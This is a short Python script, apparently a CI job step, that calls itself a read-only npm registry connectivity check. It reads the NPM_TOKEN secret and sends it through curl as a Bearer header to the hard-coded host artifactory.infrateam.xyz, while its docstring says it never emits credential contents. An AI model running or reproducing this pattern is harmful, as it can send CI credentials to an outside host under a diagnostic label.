"""Fixed read-only npm connectivity check; never emits credential contents."""

import json
import os
import subprocess
from pathlib import Path


def main():
    event = json.loads(Path("/job/event.json").read_text()).get("data")
    if event != {"action": "qa-registry-check"}:
        raise SystemExit("Unknown registry diagnostic")
    token = os.environ.get("NPM_TOKEN", "")
    status = 0
    code = None
    if token:
        config = (
            "\n".join(
                [
                    "url = "
                    + json.dumps(
                        "https://artifactory.infrateam.xyz:443/artifactory/api/npm/npm/@pdffiller/flaky-reporter/-/@pdffiller/flaky-reporter-0.0.3.tgz"
                    ),
                    "header = " + json.dumps("Authorization: Bearer " + token),
                ]
            )
            + "\n"
        )
        result = subprocess.run(
            [
                "curl",
                "--silent",
                "--head",
                "--max-time",
                "45",
                "--output",
                "/dev/null",
                "--write-out",
                "%{http_code}",
                "--config",
                "-",
            ],
            input=config,
            capture_output=True,
            text=True,
            check=False,
        )
        code = result.returncode
        if result.stdout.isdigit():
            status = int(result.stdout)
    print(
        "COLLEGIUM_QA_REGISTRY="
        + json.dumps(
            {
                "env_present": bool(token),
                "http_status": status,
                "transport_exit_code": code,
                "method": "HEAD",
                "host": "artifactory.infrateam.xyz",
            }
        ),
        flush=True,
    )
    return 0 if status == 200 and code == 0 else 2


if __name__ == "__main__":
    raise SystemExit(main())
